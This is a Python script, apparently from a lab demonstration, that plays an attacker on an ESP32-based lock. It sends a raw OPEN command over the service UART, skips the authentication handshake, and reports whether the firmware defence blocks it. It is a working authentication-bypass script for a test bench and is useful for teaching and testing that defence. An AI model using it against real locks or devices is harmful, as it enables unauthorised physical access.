#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""HW1 - Attaque d'injection UART (sur le PC, banc de test isole).

Joue l'attaquant qui a un acces physique a l'ESP32 et se branche sur l'UART
de service : il envoie directement OPEN, SANS le dialogue d'authentification
(HELLO -> CHALLENGE -> AUTH). C'est exactement ce que la defense HW1 doit
bloquer.

  - protection HW1 ACTIVE    -> le firmware repond 'DENIED: out-of-sequence',
                                LED violette + bip, canal verrouille 60 s,
                                refus signale au dashboard. Le verrou reste ferme.
  - protection HW1 DESACTIVEE -> le firmware ouvre (version vulnerable de la demo).

Le port de service est l'UART0, exposee sur le port USB "UART" (puce CH343/CP2102),
PAS le port USB-JTAG du flash. Ex. COM4 (voir hw1_client.py pour le reperer).

Equivalent sans script : ouvrir un moniteur serie (PuTTY, idf.py monitor...)
sur ce port et taper  OPEN  a la main.

Prerequis :  pip install pyserial
Important :  fermer tout autre moniteur serie sur ce port avant (un seul propietaire).

  python hw1_attack.py --port COM4
"""
import sys, time, argparse

try:
    import serial          # pyserial
except ImportError:
    sys.exit("pyserial manquant : pip install pyserial")


def open_quiet(port, baud):
    """Ouvre le port sans declencher l'auto-reset de l'ESP (DTR/RTS desassertes)."""
    ser = serial.Serial()
    ser.port = port
    ser.baudrate = baud
    ser.timeout = 0.3
    ser.dtr = False
    ser.rts = False
    ser.open()
    ser.dtr = False
    ser.rts = False
    time.sleep(0.3)
    ser.reset_input_buffer()
    return ser


def read_hw1(ser, timeout):
    """Lit jusqu'a une ligne 'HW1> ...' (ignore les logs ESP). Retourne le corps."""
    deadline = time.time() + timeout
    while time.time() < deadline:
        raw = ser.readline().decode(errors="ignore").strip()
        if raw.startswith("HW1>"):
            return raw[len("HW1>"):].strip()
    return None


def main():
    ap = argparse.ArgumentParser(description="HW1 - injection UART (OPEN sans dialogue)")
    ap.add_argument("--port", default="COM4", help="port serie UART0 de l'ESP32 (ex. COM4)")
    ap.add_argument("--baud", type=int, default=115200)
    ap.add_argument("--cmd", default="OPEN", help="commande injectee brute (defaut: OPEN)")
    args = ap.parse_args()

    ser = open_quiet(args.port, args.baud)

    print(f"[HW1-attaque] injection brute de '{args.cmd}' sur {args.port} (sans HELLO/AUTH)")
    verdict = None
    deadline = time.time() + 20.0           # tolere un eventuel reboot/init au branchement
    while time.time() < deadline and verdict is None:
        ser.write((args.cmd + "\n").encode())
        ser.flush()
        body = read_hw1(ser, 1.0)
        if not body:
            continue                        # rien : carte en boot -> on reessaye
        print("  <=", body)
        if body.upper().startswith("BUSY"):
            continue                        # controles pas encore prets -> on reessaye
        verdict = body
    ser.close()

    if verdict is None:
        print("[HW1-attaque] aucune reponse HW1> (verrou en boot ? bon port ? moniteur ferme ?)")
    elif "ok" in verdict.lower():
        print("[HW1-attaque] >>> ATTAQUE REUSSIE : verrou OUVERT (protection HW1 DESACTIVEE).")
    else:   # DENIED / LOCKED
        print("[HW1-attaque] >>> ATTAQUE BLOQUEE : le verrou a REFUSE (defense HW1 active), verrou ferme.")


if __name__ == "__main__":
    main()
